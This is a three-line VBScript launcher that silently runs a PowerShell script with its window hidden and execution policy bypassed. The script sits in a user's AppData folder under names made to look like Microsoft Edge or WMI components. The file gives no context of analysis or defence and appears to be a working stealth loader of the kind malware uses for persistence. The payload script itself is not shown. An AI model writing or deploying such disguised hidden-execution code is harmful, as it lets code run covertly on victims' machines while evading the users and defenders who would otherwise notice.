Set sh = CreateObject("WScript.Shell")
cmd = "powershell.exe -NoProfile -STA -WindowStyle Hidden -ExecutionPolicy Bypass -File ""C:\\Users\\raiha\\AppData\\Roaming\\MicrosoftEdgeRuntime\\WmiPerfAgent.ps1"""
sh.Run cmd, 0, False
